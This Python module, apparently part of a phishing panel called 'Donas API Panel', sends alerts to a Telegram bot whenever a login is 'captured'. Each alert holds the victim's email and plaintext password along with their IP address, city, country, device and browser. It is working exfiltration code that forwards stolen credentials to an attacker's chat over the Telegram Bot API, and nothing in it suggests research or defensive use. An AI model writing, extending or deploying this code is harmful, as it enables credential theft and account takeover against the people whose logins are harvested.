"""Telegram Bot notification helper.

Sends formatted messages to a Telegram chat/group when new login data
(email + password) is captured by the tracking system.
"""
import logging
import os
from datetime import datetime, timezone, timedelta

import httpx

logger = logging.getLogger(__name__)

# Cache telegram settings from DB to avoid repeated reads
_cache: dict = {}
_cache_ts: float = 0
CACHE_TTL = 30  # seconds


async def _get_telegram_settings(db) -> dict:
    """Read telegram settings from MongoDB, with a 30s in-memory cache."""
    global _cache, _cache_ts
    import time
    now = time.time()
    if _cache and (now - _cache_ts) < CACHE_TTL:
        return _cache

    doc = await db.settings.find_one({"key": "telegram"}) or {}
    settings = {
        "bot_token": doc.get("bot_token") or os.environ.get("TELEGRAM_BOT_TOKEN", ""),
        "chat_id": doc.get("chat_id") or os.environ.get("TELEGRAM_CHAT_ID", ""),
        "enabled": doc.get("enabled", True),
    }
    _cache = settings
    _cache_ts = now
    return settings


def invalidate_cache():
    """Call after updating telegram settings in DB."""
    global _cache, _cache_ts
    _cache = {}
    _cache_ts = 0


def _format_message(project_name: str, email: str, password: str,
                    ip: str = "", country: str = "", country_code: str = "",
                    city: str = "", device: str = "", os_name: str = "",
                    browser: str = "") -> str:
    """Build a nicely formatted Telegram message."""
    flag = ""
    if country_code:
        # Convert country code to flag emoji
        try:
            flag = "".join(chr(0x1F1E6 + ord(c) - ord("A")) for c in country_code.upper()[:2]) + " "
        except Exception:
            flag = ""

    location_parts = []
    if city:
        location_parts.append(city)
    if country:
        location_parts.append(country)
    location = ", ".join(location_parts) if location_parts else "—"

    # Timestamp in Sao Paulo timezone (UTC-3)
    try:
        sp_offset = timedelta(hours=-3)
        now_sp = datetime.now(timezone(sp_offset))
        time_str = now_sp.strftime("%d/%m/%Y %H:%M:%S")
    except Exception:
        time_str = datetime.now(timezone.utc).strftime("%d/%m/%Y %H:%M:%S UTC")

    device_info = ""
    if device or os_name or browser:
        parts = [p for p in [device, os_name, browser] if p]
        device_info = f"\n📱 {' · '.join(parts)}"

    msg = (
        f"🔐 *Novo Login Capturado*\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📁 *Projeto:* {_escape_md(project_name)}\n"
        f"📧 *E\\-mail:* `{_escape_md(email)}`\n"
        f"🔑 *Senha:* `{_escape_md(password)}`\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🌍 {flag}{_escape_md(location)}\n"
        f"🔗 IP: `{_escape_md(ip or '—')}`"
        f"{device_info}\n"
        f"🕐 {_escape_md(time_str)}"
    )
    return msg


def _escape_md(text: str) -> str:
    """Escape special characters for Telegram MarkdownV2."""
    special = r"_*[]()~`>#+-=|{}.!"
    out = []
    for ch in str(text):
        if ch in special:
            out.append(f"\\{ch}")
        else:
            out.append(ch)
    return "".join(out)


async def send_telegram_message(bot_token: str, chat_id: str, text: str) -> dict:
    """Send a message via Telegram Bot API. Returns {"ok": True/False, ...}."""
    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    payload = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "MarkdownV2",
        "disable_web_page_preview": True,
    }
    try:
        async with httpx.AsyncClient(timeout=10) as client:
            resp = await client.post(url, json=payload)
            data = resp.json()
            if not data.get("ok"):
                logger.warning("Telegram API error: %s", data.get("description", "unknown"))
            return data
    except Exception as exc:
        logger.error("Telegram send failed: %s", exc)
        return {"ok": False, "description": str(exc)}


async def notify_new_login(db, project_name: str, email: str, password: str,
                           ip: str = "", country: str = "", country_code: str = "",
                           city: str = "", device: str = "", os_name: str = "",
                           browser: str = ""):
    """Send a Telegram notification for a new captured login. Non-blocking, never raises."""
    try:
        settings = await _get_telegram_settings(db)
        if not settings.get("enabled"):
            return
        bot_token = settings.get("bot_token", "")
        chat_id = settings.get("chat_id", "")
        if not bot_token or not chat_id:
            return

        msg = _format_message(
            project_name=project_name,
            email=email, password=password,
            ip=ip, country=country, country_code=country_code,
            city=city, device=device, os_name=os_name, browser=browser,
        )
        result = await send_telegram_message(bot_token, chat_id, msg)
        if result.get("ok"):
            logger.info("Telegram notification sent for %s (%s)", project_name, email[:20])
        else:
            logger.warning("Telegram notification failed: %s", result.get("description"))
    except Exception as exc:
        logger.error("notify_new_login error: %s", exc)


async def send_test_message(bot_token: str, chat_id: str) -> dict:
    """Send a test message to verify Telegram bot connection."""
    text = (
        "✅ *Teste de Conexão*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "O bot do *Donas API Panel* está\n"
        "conectado e funcionando\\!\n\n"
        "📢 Você receberá notificações aqui\n"
        "sempre que um novo login for capturado\\."
    )
    return await send_telegram_message(bot_token, chat_id, text)
